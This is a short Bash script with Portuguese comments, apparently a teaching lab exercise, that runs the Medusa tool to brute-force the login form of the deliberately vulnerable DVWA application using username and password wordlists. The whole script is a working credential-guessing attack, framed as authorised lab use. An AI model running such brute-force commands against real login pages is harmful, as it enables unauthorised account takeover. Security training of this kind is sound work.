#!/usr/bin/env bash
# 03 - Força bruta no formulário de login do DVWA com Medusa
# Uso: ./03_bruteforce_dvwa.sh [IP_DO_ALVO]
# Laboratório controlado e autorizado (VirtualBox host-only) — uso educacional.
#
# OBS (honestidade): no DVWA nível Low este fluxo funciona direto.
# Em Medium/High o login usa cookie de sessão (PHPSESSID) + token anti-CSRF
# (user_token), que precisam ser capturados e tratados (Burp/Hydra/script).

set -euo pipefail
TARGET="${1:-192.168.56.101}"
USERS="$(dirname "$0")/usuarios.txt"
PASS="$(dirname "$0")/senhas.txt"

echo "[*] Medusa -> DVWA (HTTP form) em $TARGET/dvwa/login.php"
medusa -h "$TARGET" -U "$USERS" -P "$PASS" \
  -M http -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
